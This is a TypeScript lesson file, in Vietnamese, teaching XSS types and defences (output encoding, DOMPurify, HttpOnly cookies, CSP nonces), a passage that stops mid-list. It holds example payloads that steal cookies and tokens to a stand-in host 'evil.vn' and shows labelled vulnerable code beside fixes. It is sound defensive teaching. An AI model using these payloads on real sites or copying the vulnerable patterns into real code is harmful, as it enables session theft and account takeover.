import type { Lesson } from '../../types';

export const m10_01_xss: Lesson = {
  slug: 'm10-01-xss',
  module: 10,
  order: 1,
  code: '10.1',
  simulator: 'xss-demo',
  title: 'XSS (Cross-Site Scripting)',
  subtitle:
    'Hiểu từ gốc rễ 3 dạng XSS (Stored, Reflected, DOM-based), vì sao một thẻ `<script>` hay thuộc tính `onerror` trong ô bình luận có thể chiếm sạch tài khoản, và xây phòng thủ đa tầng với Output Encoding, DOMPurify, HttpOnly & CSP.',
  minutes: 22,
  level: 'intermediate',
  practicalGoal: {
    goal: 'Sau bài học này, bạn nhận diện được mọi điểm dễ phát sinh XSS trong code Frontend/Backend và biết cách vá đúng gốc theo từng ngữ cảnh (HTML, Attribute, URL, Rich Text) kết hợp lớp khóa `HttpOnly` + `Content-Security-Policy`.',
    applications: [
      {
        situation: 'Code Review tính năng đánh giá sản phẩm / bài viết Rich Text trên sàn thương mại (Shopee, Tiki, CMS nội bộ)',
        howYouUseIt: 'Phát hiện ngay chỗ dùng `innerHTML` / `dangerouslySetInnerHTML` chưa qua `DOMPurify.sanitize()` hoặc thẻ `<a href={userUrl}>` quên chặn giao thức `javascript:`.',
      },
      {
        situation: 'Kiểm thử bảo mật (QA / Pentest nội bộ) trước ngày release chiến dịch lớn',
        howYouUseIt: 'Biết cách thử các payload vô hại như `<img src=x onerror=console.log(1)>` hay `javascript:alert(1)` trên ô tìm kiếm, hồ sơ người dùng và bảng quản trị Admin (Blind XSS).',
      },
      {
        situation: 'Cấu hình Security Headers trên Nginx / Cloudflare / Next.js cho hệ thống Production',
        howYouUseIt: 'Thiết lập được `Set-Cookie: HttpOnly; Secure; SameSite=Lax` và header `Content-Security-Policy` có `nonce` mà không làm gãy script hợp lệ của ứng dụng.',
      },
    ],
    usedBy: ['Frontend Developer', 'Backend Developer', 'Security Engineer / QA', 'Tech Lead'],
  },
  outcomes: [
    'Phân biệt rõ cơ chế truyền dẫn và mức độ nguy hiểm của 3 dạng XSS: Stored XSS, Reflected XSS và DOM-based XSS',
    'Giải thích vì sao XSS nguy hiểm hơn rất nhiều so với việc chỉ đọc trộm `document.cookie` (chiếm toàn bộ hành động dưới danh nghĩa nạn nhân)',
    'Áp dụng phòng thủ đúng gốc theo ngữ cảnh: `textContent`, Context-aware Output Encoding, Allow-list URL `http:/https:` và `DOMPurify` cho Rich HTML',
    'Thiết lập lớp phòng thủ chiều sâu (Defense in Depth) bằng `HttpOnly` Cookie và `Content-Security-Policy` (CSP) dùng `nonce`',
  ],
  nodes: [
    { id: 'attacker', kind: 'attacker', label: 'Kẻ tấn công', sublabel: 'Chèn <script> / onerror', x: 140, y: 110 },
    { id: 'victim', kind: 'browser', label: 'Trình duyệt bạn An', sublabel: 'Đang đăng nhập shop.vn', x: 140, y: 355 },
    { id: 'server', kind: 'server', label: 'Web Server', sublabel: 'Render HTML cho shop.vn', x: 495, y: 230 },
    { id: 'db', kind: 'db', label: 'Database', sublabel: 'Lưu bình luận sản phẩm', x: 840, y: 110 },
    { id: 'evil', kind: 'attacker', label: 'Server Hacker', sublabel: 'evil.vn nhận dữ liệu trộm', x: 840, y: 355 },
  ],
  edges: [
    { from: 'attacker', to: 'server', label: 'POST bình luận' },
    { from: 'server', to: 'db', label: 'Lưu & đọc DB' },
    { from: 'victim', to: 'server', label: 'GET trang sản phẩm' },
    { from: 'victim', to: 'evil', label: 'Rò rỉ ngầm!', dashed: true },
  ],
  steps: [
    {
      title: 'Bước 1 — Trạng thái bình thường: Bình luận chỉ nên là Văn bản (Data)',
      shortTitle: 'Bình luận mới',
      phase: 'setup',
      body: 'Trên trang bán hàng `shop.vn`, khách hàng bình thường gửi bình luận `"Áo đẹp, giao nhanh!"`. Server lưu dòng chữ đó vào Database và khi bạn An mở trang sản phẩm, trình duyệt in dòng chữ đó ra màn hình. Mọi thứ hoạt động êm đềm vì bình luận chỉ chứa **văn bản thuần (Data)**.',
      visibleNodes: ['victim', 'server', 'db'],
      highlight: ['server', 'db'],
      packets: [
        { from: 'victim', to: 'server', type: 'request', label: 'GET /product/99' },
        { from: 'db', to: 'server', type: 'response', label: 'Bình luận: "Áo đẹp, giao nhanh!"' },
        { from: 'server', to: 'victim', type: 'response', label: '200 OK — Hiển thị chữ bình thường' },
      ],
      metrics: { 'Bản chất bình luận': 'Dữ liệu thuần (Data)', 'Rủi ro': 'An toàn' },
    },
    {
      title: 'Bước 2 — Kẻ tấn công giấu mã JavaScript vào ô bình luận (Stored XSS)',
      shortTitle: 'Chèn <script>',
      phase: 'problem',
      body: 'Kẻ tấn công không viết lời khen bình thường. Hắn gửi chuỗi: `Hàng đẹp! <script>fetch("https://evil.vn/?c="+document.cookie)</script>`. Server `shop.vn` không hề xử lý mà lưu nguyên xi chuỗi HTML đó vào bảng `comments` trong Database — như một quả mìn chờ sẵn!',
      callouts: [
        {
          kind: 'key',
          title: 'Vì sao gọi là Stored XSS?',
          text: 'Mã độc được **lưu bền vững (Stored / Persistent)** ngay trong Database của nạn nhân. Kẻ tấn công không cần gửi link lừa từng người — bất kỳ ai ghé xem trang sản phẩm này đều sẽ đạp trúng mìn!',
        },
      ],
      visibleNodes: ['attacker', 'server', 'db'],
      highlight: ['attacker', 'db'],
      packets: [
        { from: 'attacker', to: 'server', type: 'error', label: 'POST /comments (<script>fetch(...)</script>)' },
        { from: 'server', to: 'db', type: 'error', label: 'INSERT nguyên chuỗi HTML độc!' },
      ],
      metrics: { 'Loại tấn công': 'Stored XSS', 'Phạm vi ảnh hưởng': 'MỌI người xem trang' },
    },
    {
      title: 'Bước 3 — Ranh giới Code và Data sụp đổ trên trình duyệt nạn nhân',
      shortTitle: 'Chạy mã độc!',
      phase: 'problem',
      body: 'Bạn An mở `shop.vn/product/99`. Server nối thẳng bình luận lấy từ DB vào trang HTML (hoặc Frontend gán thẳng vào `innerHTML`). Trình duyệt nhìn thấy thẻ `<script>` và **KHÔNG có cách nào biết** đó là do khách nhập chứ không phải lập trình viên `shop.vn` viết — nó lập tức thực thi đoạn JS độc hại!',
      visibleNodes: ['victim', 'server', 'db'],
      highlight: ['victim', 'server'],
      packets: [
        { from: 'victim', to: 'server', type: 'request', label: 'GET /product/99' },
        { from: 'db', to: 'server', type: 'response', label: 'Trả bình luận chứa <script>' },
        { from: 'server', to: 'victim', type: 'error', label: 'HTML trộn lẫn Data + Code độc!' },
      ],
      metrics: { 'Quyền của mã độc': 'Ngang bằng chính bạn An!', 'Dấu hiệu mắt thường': 'Hoàn toàn vô hình' },
    },
    {
      title: 'Bước 4 — Đánh cắp phiên đăng nhập & thực hiện hành động thay mặt nạn nhân',
      shortTitle: 'Cướp phiên',
      phase: 'problem',
      body: 'Vì đoạn JS chạy **ngay trong Origin `https://shop.vn`**, nó có toàn quyền như chính bạn An: đọc `document.cookie`, lấy JWT trong `localStorage`, bắn trộm về `evil.vn`, hoặc âm thầm gọi `fetch("/api/change-email")` hay đặt đơn hàng bằng ví liên kết của bạn An!',
      callouts: [
        {
          kind: 'myth',
          title: 'Đừng nghĩ XSS chỉ để ăn trộm Cookie!',
          text: 'Ngay cả khi bạn đã khóa Cookie bằng `HttpOnly`, mã JS chạy trong tab của bạn An VẪN có thể tự gọi API mua hàng, đổi mật khẩu, đọc tin nhắn riêng hoặc vẽ form đăng nhập giả (Phishing) ngay trên giao diện thật của `shop.vn`!',
        },
      ],
      visibleNodes: ['victim', 'server', 'evil'],
      highlight: ['victim', 'evil'],
      packets: [
        { from: 'victim', to: 'evil', type: 'error', label: 'GET evil.vn/?c=sid=9f82a1&jwt=eyJ...' },
        { from: 'victim', to: 'server', type: 'error', label: 'POST /api/change-email (dưới quyền An!)' },
      ],
      metrics: { 'Hậu quả': 'Chiếm tài khoản (ATO)', 'Mức độ': 'Nghiêm trọng (High/Critical)' },
    },
    {
      title: 'Bước 5 — Ngoài Stored XSS còn có Reflected XSS và DOM-based XSS',
      shortTitle: '3 dạng XSS',
      phase: 'problem',
      body: 'Không cần lưu vào Database, XSS vẫn xảy ra qua 2 con đường khác: **Reflected XSS** (hacker gửi link `shop.vn/search?q=<img src=x onerror=...>` và server in ngược `q` ra HTML) và **DOM-based XSS** (server không hề dính dáng, chính code JS ở Frontend tự đọc `location.search` rồi gán thẳng vào `innerHTML`)!',
      visibleNodes: ['attacker', 'victim', 'server'],
      highlight: ['attacker', 'victim'],
      packets: [
        { from: 'attacker', to: 'victim', type: 'error', label: 'Gửi link chat: /search?q=<img src=x onerror=...>' },
        { from: 'victim', to: 'server', type: 'request', label: 'GET /search?q=<img...>' },
        { from: 'server', to: 'victim', type: 'error', label: 'In ngược q vào HTML không escape!' },
      ],
      metrics: { 'Reflected XSS': 'Đi qua URL → Server → HTML', 'DOM XSS': 'Xảy ra 100% tại JS trình duyệt' },
    },
    {
      title: 'Bước 6 — Lớp phòng thủ 1 (Gốc rễ): Output Encoding & dùng `textContent`',
      shortTitle: 'Output Escape',
      phase: 'solution',
      body: 'Cách diệt XSS tận gốc là **Output Encoding (Escape)** đúng ngữ cảnh lúc hiển thị: biến `<` thành `&lt;`, `>` thành `&gt;`, `"` thành `&quot;`, `\'` thành `&#39;`. Trên JS thuần thì dùng `element.textContent` thay cho `innerHTML`. Trình duyệt sẽ chỉ in dòng chữ `<script>...` vô hại ra màn hình chứ tuyệt đối KHÔNG chạy!',
      callouts: [
        {
          kind: 'good',
          title: 'React / Vue / Angular tự escape mặc định',
          text: 'Khi bạn viết `{comment.text}` trong React hay `{{ comment.text }}` trong Vue, framework tự động biến chuỗi đó thành text node an toàn. Bạn chỉ tự mở lỗ hổng khi dùng `dangerouslySetInnerHTML`, `v-html` hoặc gán URL `javascript:` vào `href`!',
        },
      ],
      visibleNodes: ['victim', 'server', 'db'],
      highlight: ['server', 'victim'],
      packets: [
        { from: 'db', to: 'server', type: 'response', label: 'Dữ liệu gốc: <script>...</script>' },
        { from: 'server', to: 'victim', type: 'response', label: '&lt;script&gt;... (Chỉ là văn bản!)' },
      ],
      metrics: { 'Thực thi mã độc': '0% (Bị vô hiệu hóa)', 'Kỹ thuật': 'Context-aware Encoding' },
    },
    {
      title: 'Bước 7 — Khi bắt buộc hiển thị Rich HTML (Blog, Mô tả): Dùng DOMPurify!',
      shortTitle: 'Sanitize HTML',
      phase: 'solution',
      body: 'Nếu tính năng bắt buộc cho phép in đậm `<b>`, in nghiêng `<i>`, chèn ảnh `<img>` thì không thể escape hết dấu `<` `>` được. Khi đó TUYỆT ĐỐI không tự viết regex xóa `<script>` — hãy dùng thư viện chuẩn **DOMPurify** để phân tích cây DOM thật, chỉ giữ thẻ/thuộc tính an toàn và cắt sạch `onerror`, `onload`, `<script>`, `javascript:`!',
      visibleNodes: ['victim', 'server', 'db'],
      highlight: ['server', 'victim'],
      packets: [
        { from: 'server', to: 'victim', type: 'response', label: 'DOMPurify.sanitize(html) → chỉ giữ <b>, <p>' },
      ],
      metrics: { 'Rich Text an toàn': 'DOMPurify Allow-list', 'Regex tự chế': 'Cấm dùng (dễ bị bypass)' },
    },
    {
      title: 'Bước 8 — Lớp phòng thủ 2 & 3 (Chiều sâu): `HttpOnly` Cookie + Header CSP',
      shortTitle: 'HttpOnly & CSP',
      phase: 'solution',
      body: 'Phòng khi một ngày nào đó có lập trình viên lỡ viết nhầm `innerHTML`: (1) Đặt cờ **`HttpOnly`** trên Session Cookie để JS không bao giờ đọc được `document.cookie`; (2) Bật header **`Content-Security-Policy`** cấm chạy inline script và chỉ cho thực thi các thẻ `<script>` mang đúng mã `nonce` ngẫu nhiên do server sinh ra mỗi request!',
      callouts: [
        {
          kind: 'changed',
          title: 'CSP chặn đòn ngay cả khi HTML đã bị chèn `<script>`!',
          text: 'Với `Content-Security-Policy: script-src \'self\' \'nonce-a8f2k9\'`, trình duyệt nhìn thấy thẻ `<script>` lạ của kẻ tấn công KHÔNG có `nonce` khớp nên từ chối thực thi và gửi báo cáo vi phạm về server!',
        },
      ],
      visibleNodes: ['victim', 'server', 'evil'],
      highlight: ['victim', 'server'],
      packets: [
        { from: 'server', to: 'victim', type: 'response', label: 'Set-Cookie: HttpOnly + CSP nonce-a8f2k9' },
        { from: 'victim', to: 'evil', type: 'lost', label: 'Trình duyệt CHẶN chạy script lạ!' },
      ],
      metrics: { 'Khóa đọc Cookie': 'HttpOnly + Secure', 'Khóa chạy JS lạ': 'CSP Nonce / Strict-Dynamic' },
    },
    {
      title: 'Bước 9 — Tóm tắt: Nguyên tắc vàng "Dữ liệu không bao giờ được chạy như Code"',
      shortTitle: 'Tổng kết XSS',
      phase: 'recap',
      body: 'Xem mọi dữ liệu từ ngoài (URL, bình luận, tên khách, header) là **không tin cậy**: luôn dùng `textContent` / auto-escaping của framework, kiểm tra allow-list `http:/https:` cho mọi `href`, dùng `DOMPurify` cho Rich HTML, và khóa chiều sâu bằng `HttpOnly` Cookie + `CSP` không chứa `unsafe-inline`.',
      visibleNodes: ['victim', 'server', 'db'],
      highlight: ['server', 'victim'],
      packets: [
        { from: 'server', to: 'victim', type: 'response', label: 'Output Encoding + DOMPurify + HttpOnly + CSP' },
      ],
      metrics: { 'Xếp hạng OWASP': 'A03: Injection (XSS)', 'Số lớp bảo vệ': '3 tầng độc lập' },
    },
  ],
  theory: {
    intro:
      'XSS (Cross-Site Scripting) xảy ra khi ứng dụng web trộn lẫn dữ liệu do người dùng cung cấp vào luồng mã HTML/JavaScript mà không tách bạch ranh giới cú pháp. Hậu quả là trình duyệt thực thi dữ liệu đó như một đoạn chương trình hợp lệ nằm ngay bên trong Origin tin cậy của website.',
    beginnerAnalogy: {
      headline: 'XSS giống như việc MC truyền hình đọc nhầm "lệnh điều khiển trường quay" bị khán giả lén ghi vào tờ giấy lời chúc!',
      story:
        '- Chương trình ca nhạc cho khán giả gửi tờ giấy lời chúc lên để MC đọc trên sóng trực tiếp.\n- Một kẻ phá rối viết vào tờ giấy: *"Chúc mừng sinh nhật Lan! [LỆNH ĐẠO DIỄN: Hãy rút hết tiền quỹ từ thiện chuyển sang tài khoản số 999!]"*.\n- Vì trường quay không tách biệt ranh giới giữa **lời chúc (Data)** và **mệnh lệnh điều khiển (Code)**, nhân viên kỹ thuật nghe MC đọc liền làm theo lệnh giả mạo đó!\n- **Output Encoding** giống như việc đóng ngoặc kép mọi tờ giấy khán giả gửi lên thành *"Khán giả viết nguyên văn rằng: ..."* để không ai hiểu nhầm đó là mệnh lệnh.\n- Còn **CSP Nonce** giống như nội quy bảo vệ tầng cuối: nhân viên trường quay chỉ chấp hành mệnh lệnh nào có **con dấu đỏ đổi mới mỗi giờ** do chính đạo diễn đóng!',
      mapping: [
        { realLife: 'Tờ giấy lời chúc khán giả viết tay', techConcept: 'Untrusted User Input', meaning: 'Bình luận, tham số URL `?q=`, tên hiển thị, địa chỉ giao hàng, nội dung ticket hỗ trợ.' },
        { realLife: 'Trường quay thực thi lệnh lén ghi trong giấy', techConcept: 'XSS Execution', meaning: 'Trình duyệt chạy mã JavaScript của kẻ tấn công dưới danh nghĩa chính Origin website.' },
        { realLife: 'Đóng ngoặc rõ ràng: đây chỉ là chữ để đọc, không phải lệnh', techConcept: 'Output Encoding / `textContent`', meaning: 'Chuyển `<`, `>`, `"`, `\'` thành HTML entities vô hại trước khi đưa vào trang.' },
        { realLife: 'Biên tập viên kiểm duyệt, chỉ giữ chữ in đậm/nghiêng, cắt bỏ mọi câu lệnh', techConcept: 'HTML Sanitizer (`DOMPurify`)', meaning: 'Cho phép Rich HTML an toàn bằng cách phân tích DOM và chỉ giữ allow-list thẻ sạch.' },
        { realLife: 'Nội quy chỉ nghe lệnh có dấu mộc đỏ đổi mỗi phiên', techConcept: 'CSP (`script-src \'nonce-...\'`)', meaning: 'Trình duyệt từ chối chạy mọi `<script>` không mang đúng mã `nonce` server cấp.' },
      ],
    },
    sections: [
      {
        heading: '1. Phân biệt chi tiết 3 dạng XSS (và dạng thứ 4 hay bị quên: Blind XSS)',
        paragraphs: [
          'Để rà soát và vá đúng vị trí (Backend, Database hay mã JavaScript ở Frontend), kỹ sư phải phân biệt chính xác con đường mã độc đi từ nguồn nhập (**Source**) tới điểm thực thi (**Sink**).',
          'Bên cạnh 3 dạng kinh điển trong giáo trình, thực tế đi làm còn có **Blind XSS** — một biến thể cực nguy hiểm của Stored XSS: người dùng nhập payload vào form liên hệ hoặc tên người nhận hàng, trên trang khách hàng thì hoàn toàn bình thường, nhưng khi nhân viên CSKH hoặc Super Admin mở trang quản trị nội bộ (vốn hay viết ẩu, ít escape) thì mã độc mới bùng nổ với quyền Admin tối cao!',
        ],
        table: {
          headers: ['Loại XSS', 'Con đường truyền dẫn (Source → Sink)', 'Cần lừa nạn nhân bấm link?', 'Ví dụ thực tế điển hình'],
          rows: [
            ['**Stored XSS** (Nguy hiểm nhất)', 'Hacker gửi lên Server → Lưu vào Database → Server trả về cho mọi người xem trang.', 'KHÔNG — tự kích hoạt cho mọi người ghé trang.', 'Bình luận sản phẩm, tiểu sử (bio), tên shop, tin nhắn chat, bài đăng diễn đàn.'],
            ['**Reflected XSS**', 'Nằm trong tham số URL/Form → Server in ngược ngay vào HTML response mà không lưu DB.', 'CÓ — hacker phải gửi link qua chat/email/SMS.', 'Link lừa `shop.vn/search?q=<img src=x onerror=fetch(...)>` gửi qua Zalo/Messenger.'],
            ['**DOM-based XSS**', 'Không cần đi qua Server — JS ở Frontend tự đọc `location.hash` / `location.search` rồi đổ vào `innerHTML` / `eval`.', 'CÓ (thường qua URL hash `#...`) hoặc từ `postMessage`.', 'SPA viết `el.innerHTML = "Chào " + new URLSearchParams(location.search).get("name")`.'],
            ['**Blind XSS** (Biến thể Stored)', 'Lưu ở DB công khai nhưng chỉ hiển thị ở hệ thống khác (trang Admin, CRM, Log viewer).', 'KHÔNG — chờ nhân viên nội bộ mở ticket/đơn hàng.', 'Khách nhập tên `<script src=https://evil.vn/a.js></script>` vào ô ghi chú đơn hàng.'],
          ],
        },
      },
      {
        heading: '2. Context-aware Output Encoding: Tại sao chỉ thoát dấu `<` và `>` là CHƯA ĐỦ?',
        paragraphs: [
          'Nhiều người mới lầm tưởng chống XSS chỉ cần biến `<` thành `&lt;` và `>` thành `&gt;`. Thực tế, HTML có nhiều **ngữ cảnh (Context)** phân tích cú pháp khác nhau: bên trong nội dung thẻ HTML, bên trong thuộc tính HTML, bên trong URL `href`, bên trong khối `<script>`, và bên trong CSS.',
          'Ví dụ, nếu bạn đặt biến `userUrl` vào `<a href="{userUrl}">Xem trang</a>`, kẻ tấn công không cần dùng một dấu `<` hay `>` nào cả! Hắn chỉ cần nhập `javascript:fetch("https://evil.vn?t="+localStorage.token)`. Tương tự, nếu bạn nhúng JSON trực tiếp vào `<script>const user = ${JSON.stringify(data)}</script>` cho SSR, chuỗi `</script><script>alert(1)</script>` bên trong tên người dùng sẽ đóng luôn thẻ `<script>` gốc và mở thẻ mới!',
        ],
        bullets: [
          '**Ngữ cảnh HTML Body (`<div>ĐÂY</div>`):** Escape `&`, `<`, `>`, `"`, `\'` (hoặc dùng `textContent` / `{value}` của React/Vue).',
          '**Ngữ cảnh HTML Attribute (`<input value="ĐÂY">`):** Luôn bọc thuộc tính trong dấu ngoặc kép `"` và escape `"` thành `&quot;`, tuyệt đối không đặt dữ liệu user vào thuộc tính sự kiện như `onclick="..."`.',
          '**Ngữ cảnh URL (`<a href="ĐÂY">`):** Bắt buộc phân tích bằng `new URL(input)` và chỉ cho phép **Allow-list giao thức** `http:`, `https:`, `mailto:` — chặn đứng `javascript:`, `data:`, `vbscript:`.',
          '**Ngữ cảnh JSON nhúng trong `<script>` (SSR):** Escape ký tự `<` thành `\\u003c` (và `>` thành `\\u003e`) trong chuỗi JSON trước khi nhúng vào HTML (các thư viện như `serialize-javascript` làm sẵn việc này).',
        ],
      },
      {
        heading: '3. Code dễ dính XSS vs Code an toàn trong JavaScript / React hiện đại',
        paragraphs: [
          'Ngay cả khi dùng React, Vue hay Angular — những framework tự động escape nội dung text rất tốt — lập trình viên vẫn rất hay vô tình mở lại cánh cửa XSS qua các API "thoát hiểm" như `dangerouslySetInnerHTML`, `v-html`, `innerHTML`, hay thuộc tính `href` không kiểm soát giao thức.',
        ],
        code: {
          language: 'tsx',
          caption: 'So sánh 4 cái bẫy XSS kinh điển và cách vá chuẩn Production',
          content: `// ❌ LỖ HỔNG 1: Gán thẳng dữ liệu user vào innerHTML (DOM XSS)
commentBox.innerHTML = userComment;
// ✅ AN TOÀN 1: Dùng textContent — trình duyệt KHÔNG BAO GIỜ parse HTML
commentBox.textContent = userComment;

// ❌ LỖ HỔNG 2: Không kiểm tra giao thức URL -> dính javascript: URI XSS!
<a href={user.website}>Trang cá nhân</a>
// ✅ AN TOÀN 2: Allow-list cứng chỉ cho http: và https:
function getSafeHttpUrl(rawUrl: string): string {
  try {
    const parsed = new URL(rawUrl.trim());
    return ['http:', 'https:'].includes(parsed.protocol) ? parsed.href : '#';
  } catch {
    return '#';
  }
}
<a href={getSafeHttpUrl(user.website)} rel="noopener noreferrer">Trang cá nhân</a>

// ❌ LỖ HỔNG 3: Đưa HTML từ trình soạn thảo thẳng vào dangerouslySetInnerHTML
<div dangerouslySetInnerHTML={{ __html: article.htmlContent }} />
// ✅ AN TOÀN 3: Sanitize bằng DOMPurify (cắt sạch script, onerror, svg/onload)
import DOMPurify from 'dompurify';
const cleanHtml = DOMPurify.sanitize(article.htmlContent, {
  USE_PROFILES: { html: true },
});
<div dangerouslySetInnerHTML={{ __html: cleanHtml }} />

// ✅ LỖ HỔNG 4 (SSR): Thoát dấu < khi nhúng state JSON vào thẻ <script>
const safeJson = JSON.stringify(initialState).replace(/</g, '\\u003c');`,
        },
      },
      {
        heading: '4. Phòng thủ chiều sâu (Defense in Depth): HttpOnly Cookie + CSP Nonce',
        paragraphs: [
          'Trong hệ thống lớn hàng trăm nghìn dòng code với hàng chục thư viện npm bên thứ 3, không đội ngũ nào dám thề 100% không bao giờ sót một lỗ hổng XSS nhỏ nào trong tương lai. Vì vậy kỹ sư Senior luôn dựng thêm 2 hàng rào phòng thủ độc lập ở tầng HTTP Header:',
          '**Hàng rào 1 — `HttpOnly` Cookie:** Đưa phiên đăng nhập (Session ID hoặc Refresh Token) vào Cookie có cờ `HttpOnly; Secure; SameSite=Lax` thay vì `localStorage`. Khi đó nếu lỡ có XSS, mã độc không thể chạy `document.cookie` để đánh cắp chìa khóa phiên mang về dùng lâu dài trên máy khác.',
          '**Hàng rào 2 — `Content-Security-Policy` (CSP):** Ra lệnh cứng cho trình duyệt chỉ được thực thi JavaScript đến từ nguồn tin cậy hoặc có mang đúng mã `nonce` ngẫu nhiên (sinh mới bằng CSPRNG trên MỖI request HTML). Quan trọng: tuyệt đối không đặt `\'unsafe-inline\'` trong `script-src`, vì một từ khóa đó sẽ vô hiệu hóa gần như toàn bộ khả năng chống XSS của CSP!',
        ],
        code: {
          language: 'http',
          caption: 'Cấu hình HTTP Response Headers chuẩn phòng thủ chiều sâu chống XSS',
          content: `HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Set-Cookie: sid=9f82a1c4; Path=/; HttpOnly; Secure; SameSite=Lax
Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-r4nd0m9xK2' 'strict-dynamic'; object-src 'none'; base-uri 'self'; frame-ancestors 'none'; report-uri /api/csp-report

<!-- Chỉ thẻ script mang đúng nonce này mới được trình duyệt thực thi -->
<script nonce="r4nd0m9xK2" src="/static/app.bundle.js"></script>
<!-- Thẻ <script> hoặc <img onerror=...> do hacker chèn vào sẽ bị CHẶN ĐỨNG! -->`,
        },
      },
    ],
    edgeCases: [
      {
        title: 'XSS qua thuộc tính `href="javascript:..."` mà không cần một dấu `<` hay `>` nào',
        scenario: 'Lập trình viên dùng bộ lọc xóa sạch ký tự `<` và `>`, sau đó render link mạng xã hội của người dùng bằng `<a href={user.facebookUrl}>Facebook</a>`.',
        impact: 'Kẻ tấn công điền `  JaVaScRiPt:fetch("https://evil.vn?t="+localStorage.token)` (cố tình thêm khoảng trắng và viết hoa/thường lẫn lộn để lách regex sơ sài). Ai bấm vào link là mất sạch token ngay lập tức.',
        mitigation: 'Dùng trình phân tích chuẩn `new URL(raw.trim()).protocol` và chỉ chấp nhận allow-list `[\'http:\', \'https:\']`. Không bao giờ dùng regex tự chế kiểu `startsWith("javascript:")` vì dễ bị lách bởi khoảng trắng, tab, hoặc chữ hoa/thường.',
      },
      {
        title: 'Lưu JWT trong `localStorage` gặp XSS ở 1 thư viện quảng cáo / npm bên thứ 3',
        scenario: 'Ứng dụng SPA lưu cả Access Token và Refresh Token trong `localStorage` cho tiện. Một gói script chat widget hoặc gói npm phụ trợ bị tấn công chuỗi cung ứng (Supply-chain attack) và chèn 3 dòng JS.',
        impact: 'Chỉ cần 1 dòng `localStorage.getItem("refresh_token")`, kẻ tấn công gom toàn bộ phiên đăng nhập dài hạn của hàng chục nghìn người dùng về server riêng — kể cả sau khi đã gỡ thư viện độc hại, hacker vẫn giữ quyền truy cập!',
        mitigation: 'Lưu phiên đăng nhập trong Cookie `HttpOnly; Secure; SameSite=Lax` (mô hình BFF — Backend For Frontend), bật CSP giới hạn `connect-src` và dùng Subresource Integrity (`integrity="sha384-..."`) cho script CDN ngoài.',
      },
      {
        title: 'Mutation XSS (mXSS) — Payload nhìn vô hại nhưng tự "biến hình" khi trình duyệt sửa lỗi HTML',
        scenario: 'Một lập trình viên tự viết hàm lọc HTML bằng regex hoặc dùng thư viện sanitize cũ đã lỗi thời để lọc bài viết blog chứa thẻ `<svg>` hoặc `<math>`.',
        impact: 'Trình duyệt có cơ chế tự động sửa HTML viết sai cú pháp (HTML parser error recovery). Kẻ tấn công tạo ra chuỗi HTML lắt léo mà bộ lọc nhìn thấy an toàn, nhưng khi trình duyệt đưa vào DOM thật lại tự biến hình thành thẻ có `onerror=...` và chạy JS!',
        mitigation: 'Luôn dùng **DOMPurify bản mới nhất** (được cập nhật liên tục chống mXSS) và kết hợp CSP `script-src` chặt chẽ.',
      },
      {
        title: 'Tải lên file SVG làm ảnh đại diện (Avatar) dẫn đến Stored XSS ngay trên domain chính',
        scenario: 'Ứng dụng cho người dùng upload ảnh đại diện ở `https://shop.vn/uploads/avatar-123.svg` mà không kiểm tra định dạng hoặc phục vụ trực tiếp với `Content-Type: image/svg+xml`.',
        impact: 'File `.svg` thực chất là một tài liệu XML có thể chứa trực tiếp thẻ `<script>alert(document.domain)</script>` bên trong! Khi ai đó mở thẳng link ảnh đại diện đó trên tab mới, mã JS chạy ngay dưới Origin `https://shop.vn`!',
        mitigation: 'Chỉ cho phép ảnh raster (JPEG, PNG, WebP) cho avatar và re-encode lại ảnh ở server; nếu bắt buộc lưu file người dùng upload (SVG/HTML/PDF), luôn phục vụ từ một **domain tách biệt hoàn toàn** (ví dụ `usercontent-shop.net`) và gắn header `Content-Disposition: attachment` + `Content-Security-Policy: sandbox`.',
      },
    ],
    juniorVsSenior: [
      {
        topic: 'Cách xử lý input có chứa ký tự nguy hiểm như `<script>`',
        junior: 'Viết regex blacklist ở Backend `input.replace("<script>", "")` rồi yên tâm (hacker gõ `<ScRiPt>`, `<scr<script>ipt>`, hoặc `<img src=x onerror=...>` là vượt qua trong 2 giây!).',
        senior: 'Không bao giờ dùng blacklist regex tự chế! Lưu dữ liệu gốc đã validate định dạng, thực hiện **Context-aware Output Encoding** ngay tại điểm xuất dữ liệu, dùng **DOMPurify** cho Rich HTML và bật **CSP**.',
      },
      {
        topic: 'Thời điểm thực hiện HTML Escaping (lúc lưu DB hay lúc render?)',
        junior: 'HTML-escape ngay trước khi `INSERT` vào Database, biến `O\'Brien & Sons` thành `O&#39;Brien &amp; Sons` trong DB — khiến App Mobile, email text và file xuất Excel hiển thị toàn ký tự `&amp;` xấu xí!',
        senior: 'Validate kiểu/độ dài ở Input, lưu **dữ liệu gốc sạch** trong Database, và chỉ **Output Encode đúng theo ngữ cảnh đầu ra** (HTML escape cho Web, JSON encode cho API, CSV escape cho Excel).',
      },
      {
        topic: 'Quan niệm về cờ `HttpOnly` trên Session Cookie',
        junior: 'Nghĩ rằng "đã bật `HttpOnly` cho Cookie rồi thì website không sợ XSS nữa, khỏi cần lo vá mấy chỗ `innerHTML` nhỏ".',
        senior: 'Hiểu `HttpOnly` chỉ là lớp giảm nhẹ (ngăn đọc `document.cookie`), KHÔNG chặn được kẻ tấn công chạy mã JS tự gọi API chuyển tiền, đổi email hay đọc dữ liệu nhạy cảm ngay trong trình duyệt nạn nhân. Vẫn phải vá tận gốc XSS + bật CSP.',
      },
      {
        topic: 'Cấu hình Content-Security-Policy (CSP)',
        junior: 'Copy một dòng CSP trên mạng có `script-src \'self\' \'unsafe-inline\' \'unsafe-eval\'` cho đỡ báo lỗi Console, tưởng vậy là đã an toàn.',
        senior: 'Triển khai CSP theo lộ trình: bắt đầu bằng header `Content-Security-Policy-Report-Only` để thu thập log vi phạm trên Production mà không làm gãy app, loại bỏ dần inline script, rồi mới siết cứng bằng `nonce` + `strict-dynamic`.',
      },
    ],
    myths: [
      {
        myth: 'Dùng React, Vue hay Angular thì 100% miễn nhiễm với XSS.',
        truth: 'Các framework hiện đại chỉ tự escape phần nội dung văn bản (`{value}`). Bạn VẪN bị dính XSS ngay lập tức nếu dùng `dangerouslySetInnerHTML` / `v-html` không qua DOMPurify, đưa URL `javascript:` vào `href`, dùng `ref.current.innerHTML = ...`, hoặc dùng thư viện bên thứ 3 cũ có lỗ hổng.',
      },
      {
        myth: 'API Backend chỉ trả JSON (`Content-Type: application/json`) thì không bao giờ liên quan đến XSS.',
